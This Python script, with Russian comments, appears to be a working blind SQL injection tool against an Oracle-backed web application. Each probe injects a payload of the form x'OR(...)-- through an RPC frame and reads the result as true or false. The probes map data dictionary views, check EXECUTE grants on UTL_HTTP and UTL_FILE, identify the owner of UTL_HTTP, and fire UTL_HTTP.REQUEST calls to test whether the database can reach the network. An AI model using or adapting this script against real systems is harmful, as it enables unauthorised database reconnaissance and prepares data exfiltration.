"""Словарная часть по UTL_HTTP и проверка сетевого вызова (F-14).

Задачи батареи:

  1. отделить словарь от области видимости внешнего запроса — все обращения
     к словарю квалифицированы алиасом;
  2. установить, кто владеет объектом с именем `UTL_HTTP` (в базе их, судя
     по длине `MIN(OWNER)`, больше одного — владелец не SYS и не длина 15);
  3. проверить, что видны именно *подпрограммы* пакета, а не только строки
     пакета, — по `ALL_PROCEDURES` (у него есть `PROCEDURE_NAME` и
     `OBJECT_TYPE`, где `FUNCTION`/`PROCEDURE` различают вид вызова);
  4. проверить сетевой вызов на «тихих» адресах с длинным таймаутом: если
     соединение начинается, ответ задерживается; если отказ мгновенный —
     до сети дело не доходит.

Запуск: python3 tools/grp/exec_ident3.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8
MAX_PAYLOAD = 100

PROBES = [
    # --- 1. видны ли строки пакета и его подпрограммы -----------------------
    ('строки пакета DBMS_UTILITY видны',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='DBMS_UTILITY')"),
    ('видны строки с именем аргумента (подпрограммы)',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.ARGUMENT_NAME IS NOT NULL)"),
    ('подпрограмма видна по OBJECT_NAME',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.OBJECT_NAME='GET_HASH_VALUE')"),
    ('ALL_PROCEDURES: пакет UTL_HTTP виден',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES P WHERE P.OBJECT_NAME='UTL_HTTP')"),
    ('ALL_PROCEDURES: есть подпрограмма REQUEST',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES P WHERE P.PROCEDURE_NAME='REQUEST')"),
    ('ALL_PROCEDURES: REQUEST принадлежит UTL_HTTP',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES P WHERE P.OBJECT_NAME='UTL_HTTP'"
     " AND P.PROCEDURE_NAME='REQUEST')"),
    ('ALL_PROCEDURES: видны подпрограммы UTL_FILE',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES P WHERE P.OBJECT_NAME='UTL_FILE')"),
    # --- 2. привилегия: грант виден по квалифицированным именам ------------
    ('грант EXECUTE на UTL_HTTP есть',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.PRIVILEGE='EXECUTE')"),
    ('грант выдан роли PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.GRANTEE='PUBLIC')"),
    ('грант EXECUTE на UTL_FILE есть',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_FILE'"
     " AND P.PRIVILEGE='EXECUTE')"),
    # --- 3. кто владеет объектом с именем UTL_HTTP --------------------------
    ('длина владельца UTL_HTTP не больше 10',
     "LENGTH((SELECT MIN(A.OWNER) FROM ALL_OBJECTS A"
     " WHERE A.OBJECT_NAME='UTL_HTTP'))<=10"),
    ('длина владельца UTL_HTTP больше 10',
     "LENGTH((SELECT MIN(A.OWNER) FROM ALL_OBJECTS A"
     " WHERE A.OBJECT_NAME='UTL_HTTP'))>10"),
    ('владелец UTL_HTTP — MDSYS',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='MDSYS')"),
    ('владелец UTL_HTTP — ORDSYS',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='ORDSYS')"),
    ('владелец UTL_HTTP — DBSNMP',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='DBSNMP')"),
    ('владелец UTL_HTTP — WMSYS',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='WMSYS')"),
    ('владелец UTL_HTTP — CTXSYS',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='CTXSYS')"),
    ('владелец UTL_HTTP — PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='PUBLIC')"),
    ('объект UTL_HTTP — пакет',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OBJECT_TYPE='PACKAGE')"),
    ('объект UTL_HTTP — синоним',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OBJECT_TYPE='SYNONYM')"),
    ('объект UTL_HTTP — функция',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OBJECT_TYPE='FUNCTION')"),
    # --- 4. сетевой вызов: начинается ли соединение -------------------------
    ('сетевой вызов на TEST-NET-2 (долгая задержка?)',
     "UTL_HTTP.REQUEST('http://198.51.100.1:80/') IS NOT NULL"),
    ('сетевой вызов на приватный адрес (долгая задержка?)',
     "UTL_HTTP.REQUEST('http://10.255.255.1:80/') IS NOT NULL"),
]


def raw(cond, timeout=180):
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=timeout)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Словарь читается только по квалифицированным именам. '
                 'Ложь и ошибка Oracle неразличимы — приложение отдаёт их '
                 'одинаково.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident3.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
